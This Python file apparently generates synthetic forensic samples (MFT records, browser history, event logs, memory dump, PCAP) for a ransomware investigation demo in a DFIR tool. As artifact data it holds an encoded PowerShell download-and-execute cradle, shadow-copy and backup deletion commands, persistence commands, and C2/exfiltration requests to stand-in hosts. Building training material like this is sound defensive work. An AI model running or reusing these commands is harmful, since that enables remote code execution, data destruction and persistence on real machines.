"""Generates real binary/SQLite forensic sample evidence and seeds the OpenDFIR flagship demo cases."""

import json
import socket
import sqlite3
import struct
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Dict, Optional

from opendfir.config import SAMPLES_DIR, ensure_directories
from opendfir.db import ForensicDatabase
from opendfir.engines.pipeline import ingest_and_analyze_evidence


def iso_to_filetime(iso_str: str) -> int:
    """Convert ISO-8601 UTC timestamp to Windows 64-bit FILETIME (100-ns intervals since 1601-01-01)."""
    dt = datetime.strptime(iso_str, "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=timezone.utc)
    return int(dt.timestamp() * 10_000_000) + 116444736000000000


def iso_to_webkit(iso_str: str) -> int:
    """Convert ISO-8601 UTC timestamp to Chrome WebKit microseconds since 1601-01-01."""
    dt = datetime.strptime(iso_str, "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=timezone.utc)
    return int(dt.timestamp() * 1_000_000) + 11644473600000000


def build_single_mft_record(
    filename: str,
    si_created_iso: str,
    fn_created_iso: str,
    file_size: int,
    is_deleted: bool = False,
    ads_name: Optional[str] = None,
    payload_preview: bytes = b"",
) -> bytes:
    """Construct a binary 1024-byte NTFS $MFT 'FILE' record with $STANDARD_INFORMATION, $FILE_NAME, and $DATA."""
    buf = bytearray(1024)
    buf[0:4] = b"FILE"
    attr_offset = 56
    flags = 0x00 if is_deleted else 0x01
    struct.pack_into("<H", buf, 20, attr_offset)
    struct.pack_into("<H", buf, 22, flags)

    pos = attr_offset

    # 1. Attribute 0x10 ($STANDARD_INFORMATION)
    si_c = iso_to_filetime(si_created_iso)
    si_m = iso_to_filetime(fn_created_iso)
    si_val = struct.pack("<QQQQ", si_c, si_m, si_m, si_m)
    si_attr_len = 24 + len(si_val)
    struct.pack_into("<IIBBHHHIHH", buf, pos, 0x10, si_attr_len, 0, 0, 24, 0, 0, len(si_val), 24, 0)
    buf[pos + 24 : pos + 24 + len(si_val)] = si_val
    pos += si_attr_len

    # 2. Attribute 0x30 ($FILE_NAME)
    fn_bytes = filename.encode("utf-16-le")
    fn_c = iso_to_filetime(fn_created_iso)
    fn_header = bytearray(66)
    struct.pack_into("<Q", fn_header, 8, fn_c)
    struct.pack_into("<Q", fn_header, 48, file_size)
    fn_header[64] = len(filename)
    fn_val = bytes(fn_header) + fn_bytes
    fn_attr_len = (24 + len(fn_val) + 7) & ~7
    struct.pack_into("<IIBBHHHIHH", buf, pos, 0x30, fn_attr_len, 0, 0, 24, 0, 1, len(fn_val), 24, 0)
    buf[pos + 24 : pos + 24 + len(fn_val)] = fn_val
    pos += fn_attr_len

    # 3. Attribute 0x80 ($DATA - unnamed or ADS)
    if ads_name:
        ads_bytes = ads_name.encode("utf-16-le")
        name_off = 24
        val_off = (24 + len(ads_bytes) + 7) & ~7
        data_attr_len = (val_off + len(payload_preview) + 7) & ~7
        struct.pack_into(
            "<IIBBHHHIHH",
            buf,
            pos,
            0x80,
            data_attr_len,
            0,
            len(ads_name),
            name_off,
            0,
            2,
            len(payload_preview),
            val_off,
            0,
        )
        buf[pos + name_off : pos + name_off + len(ads_bytes)] = ads_bytes
        buf[pos + val_off : pos + val_off + len(payload_preview)] = payload_preview
        pos += data_attr_len
    elif payload_preview:
        val_off = 24
        data_attr_len = (val_off + len(payload_preview) + 7) & ~7
        struct.pack_into(
            "<IIBBHHHIHH",
            buf,
            pos,
            0x80,
            data_attr_len,
            0,
            0,
            24,
            0,
            2,
            len(payload_preview),
            val_off,
            0,
        )
        buf[pos + val_off : pos + val_off + len(payload_preview)] = payload_preview
        pos += data_attr_len

    # End marker
    struct.pack_into("<I", buf, pos, 0xFFFFFFFF)
    return bytes(buf)


def generate_ntfs_mft_file(dest: Path) -> Path:
    """Create a multi-record binary NTFS $MFT stream with deleted files, timestomping, and ADS."""
    rec0 = build_single_mft_record(
        filename="invoice_urgent_Q3.docm",
        si_created_iso="2026-08-04T14:22:15Z",
        fn_created_iso="2026-08-04T14:22:15Z",
        file_size=148920,
        is_deleted=False,
        payload_preview=b"AutoOpen powershell.exe -NoP -NonI -W Hidden -Enc invoice_urgent_Q3.docm",
    )
    # Timestomped ransomware binary ($SI backdated to 2021 while $FN is 2026-08-04) + hidden ADS
    rec1 = build_single_mft_record(
        filename="nightfall_crypt.exe",
        si_created_iso="2021-03-14T08:00:00Z",
        fn_created_iso="2026-08-04T14:22:40Z",
        file_size=412672,
        is_deleted=False,
        ads_name="c2_beacon_cfg.bin",
        payload_preview=b"vssadmin.exe delete shadows /all /quiet YOUR NETWORK HAS BEEN ENCRYPTED BY NIGHTFALL .nightfall_locked",
    )
    # Deleted reflective loader DLL recovered from MFT slack
    rec2 = build_single_mft_record(
        filename="stage2_beacon.dll",
        si_created_iso="2026-08-04T14:22:28Z",
        fn_created_iso="2026-08-04T14:22:28Z",
        file_size=219136,
        is_deleted=True,
        payload_preview=b"ReflectiveLoader 185.220.101.44 cdn-update-telemetry.com VirtualAllocEx CryptEncrypt",
    )
    rec3 = build_single_mft_record(
        filename="README_NIGHTFALL_DECRYPT.txt",
        si_created_iso="2026-08-04T14:23:10Z",
        fn_created_iso="2026-08-04T14:23:10Z",
        file_size=4096,
        is_deleted=False,
        payload_preview=b"YOUR NETWORK HAS BEEN ENCRYPTED BY NIGHTFALL. All files have .nightfall_locked extension.",
    )
    dest.write_bytes(rec0 + rec1 + rec2 + rec3)
    return dest


def generate_chrome_sqlite_file(dest: Path) -> Path:
    """Create a genuine Google Chrome SQLite database with urls, downloads, cookies, and cache_entries."""
    if dest.exists():
        dest.unlink()
    conn = sqlite3.connect(str(dest))
    try:
        conn.executescript(
            """
            CREATE TABLE urls (
                id INTEGER PRIMARY KEY,
                url TEXT,
                title TEXT,
                visit_count INTEGER,
                last_visit_time INTEGER
            );
            CREATE TABLE downloads (
                id INTEGER PRIMARY KEY,
                target_path TEXT,
                tab_url TEXT,
                total_bytes INTEGER,
                start_time INTEGER,
                mime_type TEXT
            );
            CREATE TABLE cookies (
                creation_utc INTEGER,
                host_key TEXT,
                name TEXT,
                path TEXT,
                is_secure INTEGER,
                is_httponly INTEGER
            );
            CREATE TABLE cache_entries (
                resource_url TEXT,
                content_type TEXT,
                payload_size INTEGER,
                cached_at_webkit INTEGER,
                sha256_payload TEXT
            );
            """
        )
        conn.executemany(
            "INSERT INTO urls (url, title, visit_count, last_visit_time) VALUES (?, ?, ?, ?)",
            [
                (
                    "https://mail.corp-finance.local/inbox/msg-8821",
                    "Urgent Q3 Vendor Invoice Approval Required",
                    2,
                    iso_to_webkit("2026-08-04T14:21:40Z"),
                ),
                (
                    "https://docs-portal-share.net/payload/invoice_urgent_Q3.docm",
                    "External Document Portal - Download Invoice_Urgent_Q3.docm",
                    1,
                    iso_to_webkit("2026-08-04T14:22:02Z"),
                ),
                (
                    "https://cdn-update-telemetry.com/stager.ps1",
                    "404 Not Found",
                    1,
                    iso_to_webkit("2026-08-04T14:22:22Z"),
                ),
            ],
        )
        conn.executemany(
            "INSERT INTO downloads (target_path, tab_url, total_bytes, start_time, mime_type) VALUES (?, ?, ?, ?, ?)",
            [
                (
                    "C:\\Users\\j.miller\\Downloads\\invoice_urgent_Q3.docm",
                    "https://docs-portal-share.net/payload/invoice_urgent_Q3.docm",
                    148920,
                    iso_to_webkit("2026-08-04T14:22:08Z"),
                    "application/vnd.ms-word.document.macroEnabled.12",
                ),
            ],
        )
        conn.executemany(
            "INSERT INTO cookies (creation_utc, host_key, name, path, is_secure, is_httponly) VALUES (?, ?, ?, ?, ?, ?)",
            [
                (
                    iso_to_webkit("2026-08-04T14:22:01Z"),
                    ".docs-portal-share.net",
                    "phish_track_sid",
                    "/",
                    1,
                    0,
                ),
                (
                    iso_to_webkit("2026-08-04T13:10:00Z"),
                    "mail.corp-finance.local",
                    "OWA_SESSION_AUTH",
                    "/",
                    1,
                    1,
                ),
            ],
        )
        conn.executemany(
            "INSERT INTO cache_entries (resource_url, content_type, payload_size, cached_at_webkit, sha256_payload) VALUES (?, ?, ?, ?, ?)",
            [
                (
                    "https://cdn-update-telemetry.com/stage2_beacon.dll",
                    "application/x-msdownload",
                    219136,
                    iso_to_webkit("2026-08-04T14:22:27Z"),
                    "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
                )
            ],
        )
        conn.commit()
    finally:
        conn.close()
    return dest


def generate_binary_prefetch_file(dest: Path) -> Path:
    """Create a binary Windows 10/11 Prefetch (.pf) file with 'SCCA' signature and execution timestamps."""
    buf = bytearray(256)
    struct.pack_into("<I", buf, 0x00, 0x1E)  # Win10/11 Prefetch version 30
    buf[0x04:0x08] = b"SCCA"
    exe_utf16 = "POWERSHELL.EXE\x00".encode("utf-16-le")
    buf[0x10 : 0x10 + len(exe_utf16)] = exe_utf16
    struct.pack_into("<I", buf, 0x4C, 0xA8F31C09)  # Prefetch Hash
    struct.pack_into("<Q", buf, 0x80, iso_to_filetime("2026-08-04T14:22:20Z"))
    struct.pack_into("<I", buf, 0xD0, 4)  # Run count = 4
    dest.write_bytes(bytes(buf))
    return dest


def generate_windows_artifacts_bundle(dest: Path) -> Path:
    """Create a rich Windows Event Log, Registry, Prefetch, USB History, Startup, and Scheduled Task capture."""
    bundle: Dict[str, Any] = {
        "host": "WS-FINANCE-04",
        "os_version": "Windows 11 Enterprise 23H2 (Build 22631)",
        "event_logs": [
            {
                "event_id": 4624,
                "channel": "Security",
                "timestamp": "2026-08-04T14:15:00Z",
                "user": "FINANCE\\j.miller",
                "title": "Interactive Workstation Logon",
                "summary": "User FINANCE\\j.miller logged on interactively (LogonType=2) to WS-FINANCE-04",
                "is_suspicious": False,
                "severity": "INFO",
            },
            {
                "event_id": 4688,
                "channel": "Security",
                "timestamp": "2026-08-04T14:22:15Z",
                "user": "FINANCE\\j.miller",
                "process_name": "WINWORD.EXE",
                "command_line": '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" "C:\\Users\\j.miller\\Downloads\\invoice_urgent_Q3.docm"',
                "title": "User Opened Suspicious Macro Document",
                "summary": "User opened suspicious document invoice_urgent_Q3.docm in Microsoft Word (WINWORD.EXE)",
                "mitre_tactic": "Initial Access",
                "mitre_technique": "T1566.001",
                "is_suspicious": True,
                "severity": "HIGH",
            },
            {
                "event_id": 4104,
                "channel": "Microsoft-Windows-PowerShell/Operational",
                "timestamp": "2026-08-04T14:22:20Z",
                "user": "FINANCE\\j.miller",
                "process_name": "powershell.exe",
                "command_line": "powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwAHMAOgAvAC8AYwBkAG4ALQB1AHAAZABhAHQAZQAtAHQAZQBsAGUAbQBlAHQAcgB5AC4AYwBvAG0ALwBzAHQAYQBnAGUAcgAuAHAAcwAxACcAKQA=",
                "title": "PowerShell Encoded Stager Execution Detected",
                "summary": "PowerShell execution detected (spawned by WINWORD.EXE) running Base64 encoded WebClient DownloadString cradle to cdn-update-telemetry.com",
                "mitre_tactic": "Execution",
                "mitre_technique": "T1059.001",
                "is_suspicious": True,
                "severity": "CRITICAL",
            },
            {
                "event_id": 4698,
                "channel": "Security",
                "timestamp": "2026-08-04T14:22:45Z",
                "user": "FINANCE\\j.miller",
                "command_line": 'schtasks.exe /Create /SC ONLOGON /TN "TelemetrySyncTask" /TR "C:\\ProgramData\\Nightfall\\nightfall_crypt.exe --persist" /RU SYSTEM',
                "title": "Malicious Scheduled Task Created for Persistence",
                "summary": "Scheduled task 'TelemetrySyncTask' registered to execute C:\\ProgramData\\Nightfall\\nightfall_crypt.exe as SYSTEM",
                "mitre_tactic": "Persistence",
                "mitre_technique": "T1053.005",
                "is_suspicious": True,
                "severity": "HIGH",
            },
            {
                "event_id": 4688,
                "channel": "Security",
                "timestamp": "2026-08-04T14:22:58Z",
                "user": "NT AUTHORITY\\SYSTEM",
                "process_name": "vssadmin.exe",
                "command_line": "vssadmin.exe delete shadows /all /quiet && wbadmin DELETE SYSTEMSTATEBACKUP -keepVersions:0",
                "title": "Volume Shadow Copy Deletion Prior to Encryption",
                "summary": "vssadmin.exe delete shadows /all /quiet executed to inhibit system recovery before ransomware mass file encryption",
                "mitre_tactic": "Impact",
                "mitre_technique": "T1490",
                "is_suspicious": True,
                "severity": "CRITICAL",
            },
        ],
        "registry": [
            {
                "category": "Windows Registry (Run Persistence)",
                "key_path": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                "value_name": "NightfallUpdater",
                "value_data": "C:\\Users\\j.miller\\AppData\\Roaming\\Nightfall\\nightfall_crypt.exe --background",
                "last_write_time": "2026-08-04T14:22:42Z",
                "mitre_tactic": "Persistence",
                "mitre_technique": "T1547.001",
                "is_suspicious": True,
                "severity": "CRITICAL",
            },
            {
                "category": "Windows Registry (Services)",
                "key_path": "HKLM\\SYSTEM\\CurrentControlSet\\Services\\WinDefendTelemetrySvc",
                "value_name": "ImagePath",
                "value_data": "rundll32.exe C:\\ProgramData\\Nightfall\\stage2_beacon.dll,ReflectiveLoader",
                "last_write_time": "2026-08-04T14:22:48Z",
                "mitre_tactic": "Persistence",
                "mitre_technique": "T1543.003",
                "is_suspicious": True,
                "severity": "CRITICAL",
            },
        ],
        "usb_history": [
            {
                "device_name": "SanDisk Cruzer Blade 64GB",
                "vendor_id": "0781",
                "product_id": "5567",
                "serial_number": "4C530001190822114320",
                "first_connected": "2026-08-04T11:05:12Z",
                "last_connected": "2026-08-04T14:18:00Z",
                "mount_point": "E:\\",
                "is_suspicious": False,
                "severity": "INFO",
            }
        ],
        "startup_programs": [
            {
                "program_name": "NightfallSync.lnk",
                "location": "C:\\Users\\j.miller\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup",
                "command": "powershell.exe -WindowStyle Hidden -File C:\\ProgramData\\Nightfall\\watchdog.ps1",
                "timestamp": "2026-08-04T14:22:44Z",
                "is_suspicious": True,
                "severity": "HIGH",
            }
        ],
        "scheduled_tasks": [
            {
                "task_name": "\\Microsoft\\Windows\\TelemetrySyncTask",
                "action_command": "C:\\ProgramData\\Nightfall\\nightfall_crypt.exe --persist",
                "run_as_user": "NT AUTHORITY\\SYSTEM",
                "trigger": "At system startup and every 15 minutes",
                "created_at": "2026-08-04T14:22:45Z",
                "is_suspicious": True,
                "severity": "HIGH",
            }
        ],
    }
    dest.write_text(json.dumps(bundle, indent=2), encoding="utf-8")
    return dest


def generate_memory_dump_file(dest: Path) -> Path:
    """Create a hybrid physical memory dump containing Volatility-compatible structures and raw carved strings."""
    manifest = {
        "os_profile": "Win11x64_22631",
        "capture_timestamp": "2026-08-04T14:25:00Z",
        "processes": [
            {
                "pid": 4,
                "ppid": 0,
                "name": "System",
                "parent_name": "None",
                "command_line": "System",
                "create_time": "2026-08-04T07:00:00Z",
                "severity": "INFO",
                "is_suspicious": False,
            },
            {
                "pid": 3412,
                "ppid": 2104,
                "name": "WINWORD.EXE",
                "parent_name": "explorer.exe",
                "command_line": '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" "C:\\Users\\j.miller\\Downloads\\invoice_urgent_Q3.docm"',
                "create_time": "2026-08-04T14:22:15Z",
                "severity": "HIGH",
                "is_suspicious": True,
            },
            {
                "pid": 4820,
                "ppid": 3412,
                "name": "powershell.exe",
                "parent_name": "WINWORD.EXE",
                "command_line": "powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAAp...",
                "create_time": "2026-08-04T14:22:20Z",
                "severity": "CRITICAL",
                "mitre_technique": "T1059.001",
                "is_suspicious": True,
            },
            {
                "pid": 2784,
                "ppid": 788,
                "name": "svchost.exe",
                "parent_name": "services.exe",
                "command_line": "C:\\Windows\\System32\\svchost.exe -k netsvcs -p",
                "create_time": "2026-08-04T14:22:32Z",
                "anomaly_reason": "Hollowed process hosting unlinked Reflective Cobalt Strike / Nightfall C2 Beacon",
                "severity": "CRITICAL",
                "mitre_technique": "T1055.012",
                "is_suspicious": True,
            },
            {
                "pid": 5916,
                "ppid": 4820,
                "name": "nightfall_crypt.exe",
                "parent_name": "powershell.exe",
                "command_line": "C:\\ProgramData\\Nightfall\\nightfall_crypt.exe --threads 16 --encrypt-all --ext .nightfall_locked",
                "create_time": "2026-08-04T14:23:02Z",
                "anomaly_reason": "Active Ransomware Encryptor spawning multi-threaded CryptoAPI workers",
                "severity": "CRITICAL",
                "mitre_technique": "T1486",
                "is_suspicious": True,
            },
        ],
        "network_connections": [
            {
                "pid": 4820,
                "process_name": "powershell.exe",
                "protocol": "TCPv4",
                "local_address": "10.20.4.15:49812",
                "remote_address": "185.220.101.44:443",
                "state": "ESTABLISHED",
                "timestamp": "2026-08-04T14:22:35Z",
                "threat_note": "External C2 connection created to known Nightfall C2 node (185.220.101.44:443)",
                "mitre_technique": "T1071.001",
                "is_suspicious": True,
                "severity": "CRITICAL",
            },
            {
                "pid": 2784,
                "process_name": "svchost.exe",
                "protocol": "TCPv4",
                "local_address": "10.20.4.15:49844",
                "remote_address": "45.133.1.88:8443",
                "state": "ESTABLISHED",
                "timestamp": "2026-08-04T14:22:50Z",
                "threat_note": "Reflective Beacon heartbeat & key escrow channel to 45.133.1.88:8443",
                "mitre_technique": "T1041",
                "is_suspicious": True,
                "severity": "CRITICAL",
            },
        ],
        "loaded_modules": [
            {
                "pid": 2784,
                "process_name": "svchost.exe",
                "dll_path": "C:\\ProgramData\\Nightfall\\stage2_beacon.dll",
                "base_address": "0x00007FF81A400000",
                "size_bytes": 219136,
                "unlinked_from_peb": True,
                "signed": False,
                "timestamp": "2026-08-04T14:22:33Z",
                "mitre_technique": "T1620",
                "is_suspicious": True,
                "severity": "CRITICAL",
            }
        ],
        "malware_indicators": [
            {
                "pid": 2784,
                "process_name": "svchost.exe",
                "vad_address": "0x0000021480090000",
                "protection": "PAGE_EXECUTE_READWRITE",
                "indicator_type": "Reflective PE Header & Shellcode Stub in Unbacked VAD",
                "hex_preview": "4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00 fc 48 83 e4 f0 e8 c0 00 00 00",
                "description": "Detected unbacked RWX memory region containing MZ header and x64 Cobalt Strike / Nightfall reflective loader stub",
                "timestamp": "2026-08-04T14:22:34Z",
                "mitre_technique": "T1055.012",
                "severity": "CRITICAL",
            },
            {
                "pid": 5916,
                "process_name": "nightfall_crypt.exe",
                "vad_address": "0x000001B93F000000",
                "protection": "PAGE_EXECUTE_READWRITE",
                "indicator_type": "In-Memory ChaCha20-RSA4096 Key Schedule & Ransom Note Buffer",
                "hex_preview": "59 4f 55 52 20 4e 45 54 57 4f 52 4b 20 48 41 53 20 42 45 45 4e 20 45 4e 43 52",
                "description": "Active encryption key schedule and ransom note template in process heap",
                "timestamp": "2026-08-04T14:23:05Z",
                "mitre_technique": "T1486",
                "severity": "CRITICAL",
            },
        ],
    }

    raw_carve_tail = (
        b"\n---END_MANIFEST---\n"
        b"MZ\x90\x00\x03\x00\x00\x00PAGE_EXECUTE_READWRITE\x00"
        b"https://cdn-update-telemetry.com/stager.ps1\x00"
        b"https://exfil-vault-sync.io/upload\x00"
        b"185.220.101.44:443\x0045.133.1.88:8443\x00"
        b"\\\\.\\pipe\\msagent_9921\x00ReflectiveLoader\x00"
        b"powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgA\x00"
        b"vssadmin.exe delete shadows /all /quiet\x00"
        b"YOUR NETWORK HAS BEEN ENCRYPTED BY NIGHTFALL\x00"
    )
    payload = b"PAGEDUMP_X64\x00OPENDFIR_MEM_MANIFEST:" + json.dumps(manifest).encode("utf-8") + raw_carve_tail
    dest.write_bytes(payload)
    return dest


def generate_pcap_file(dest: Path) -> Path:
    """Create a real binary libpcap (.pcap) packet capture with Ethernet/IPv4/TCP C2 packets."""
    # Global PCAP header (magic 0xd4c3b2a1 little endian, version 2.4, snaplen 65535, linktype 1 = Ethernet)
    global_hdr = struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1)
    packets = bytearray(global_hdr)

    def add_tcp_packet(iso_ts: str, src_ip: str, src_port: int, dst_ip: str, dst_port: int, payload: bytes) -> None:
        ts_sec = int(datetime.strptime(iso_ts, "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=timezone.utc).timestamp())
        eth = b"\x00\x16\x3e\xaa\xbb\xcc\x00\x16\x3e\x11\x22\x33\x08\x00"
        tot_len = 20 + 20 + len(payload)
        ip_hdr = struct.pack(
            "!BBHHHBBH4s4s",
            0x45,
            0,
            tot_len,
            0x1234,
            0,
            64,
            6,
            0,
            socket.inet_aton(src_ip),
            socket.inet_aton(dst_ip),
        )
        tcp_hdr = struct.pack("!HHIIBBHHH", src_port, dst_port, 1000, 1000, 0x50, 0x18, 8192, 0, 0)
        frame = eth + ip_hdr + tcp_hdr + payload
        pkt_hdr = struct.pack("<IIII", ts_sec, 0, len(frame), len(frame))
        packets.extend(pkt_hdr + frame)

    add_tcp_packet(
        "2026-08-04T14:22:35Z",
        "10.20.4.15",
        49812,
        "185.220.101.44",
        443,
        b"POST /beacon/checkin HTTP/1.1\r\nHost: cdn-update-telemetry.com\r\nUser-Agent: NightfallAgent/2.1\r\n\r\n",
    )
    add_tcp_packet(
        "2026-08-04T14:22:52Z",
        "10.20.4.15",
        49844,
        "45.133.1.88",
        8443,
        b"POST /exfil/key_escrow HTTP/1.1\r\nHost: exfil-vault-sync.io\r\nX-Host-ID: WS-FINANCE-04\r\n\r\n",
    )
    dest.write_bytes(bytes(packets))
    return dest


def seed_demo_investigation(db: Optional[ForensicDatabase] = None, force: bool = False) -> Dict[str, Any]:
    """Generate sample forensic files and populate the flagship Operation Nightfall investigation case."""
    ensure_directories()
    db = db or ForensicDatabase()

    existing = db.list_cases()
    if existing and not force:
        return {"seeded": False, "reason": "Cases already exist", "cases": existing}

    mft_path = generate_ntfs_mft_file(SAMPLES_DIR / "ntfs_mft_ws_finance_04.bin")
    chrome_path = generate_chrome_sqlite_file(SAMPLES_DIR / "chrome_history_j_miller.sqlite")
    pf_path = generate_binary_prefetch_file(SAMPLES_DIR / "POWERSHELL.EXE-A8F31C09.pf")
    win_path = generate_windows_artifacts_bundle(SAMPLES_DIR / "windows_artifacts_ws_finance_04.json")
    mem_path = generate_memory_dump_file(SAMPLES_DIR / "ws_finance_04_physical_memory.dmp")
    pcap_path = generate_pcap_file(SAMPLES_DIR / "egress_c2_traffic_capture.pcap")

    case1 = db.create_case(
        case_number="DFIR-2026-0101",
        title="Operation Nightfall — Enterprise Ransomware & Reflective C2 Intrusion",
        description=(
            "Full-scope digital forensics investigation of finance workstation WS-FINANCE-04 following "
            "a spearphishing macro lure (invoice_urgent_Q3.docm), encoded PowerShell stager execution, "
            "reflective DLL process hollowing into svchost.exe, C2 beacon communication to 185.220.101.44, "
            "Volume Shadow Copy deletion, and Nightfall ransomware execution."
        ),
        assigned_investigator="Mohamed Lefi",
        severity="CRITICAL",
        tags=["Ransomware", "Nightfall", "MemoryForensics", "NTFS-$MFT", "MITRE-ATT&CK"],
        actor="Mohamed Lefi",
    )
    cid = case1["id"]

    for fpath, ev_type in [
        (chrome_path, "browser_profile"),
        (mft_path, "disk_image"),
        (pf_path, "log_file"),
        (win_path, "log_file"),
        (mem_path, "memory_dump"),
        (pcap_path, "network_capture"),
    ]:
        ingest_and_analyze_evidence(
            db=db,
            case_id=cid,
            source_path=fpath,
            filename=fpath.name,
            evidence_type=ev_type,
            source_host="WS-FINANCE-04",
            acquired_by="Mohamed Lefi",
            encrypt_in_vault=True,
            auto_analyze=True,
        )

    db.add_case_note(
        case_id=cid,
        author="Mohamed Lefi",
        note_type="FINDING",
        content=(
            "Confirmed initial access via Chrome download of `invoice_urgent_Q3.docm` from `docs-portal-share.net` "
            "at 14:22:08 UTC. Five seconds after opening in WINWORD.EXE (14:22:15 UTC), PowerShell executed an "
            "encoded stager (14:22:20 UTC) and established an outbound C2 session to `185.220.101.44:443` (14:22:35 UTC)."
        ),
    )
    db.add_case_note(
        case_id=cid,
        author="Sara Chen",
        note_type="CONTAINMENT",
        content=(
            "NTFS $MFT analysis revealed anti-forensic timestomping on `nightfall_crypt.exe` ($SI Created backdated "
            "to 2021-03-14) and an unallocated/deleted reflective loader `stage2_beacon.dll`. Host isolated at switch port."
        ),
    )

    return {
        "seeded": True,
        "primary_case": db.get_case(cid),
        "sample_files_generated": [
            str(chrome_path),
            str(mft_path),
            str(pf_path),
            str(win_path),
            str(mem_path),
            str(pcap_path),
        ],
    }


if __name__ == "__main__":
    res = seed_demo_investigation(force=False)
    print(json.dumps(res, indent=2))
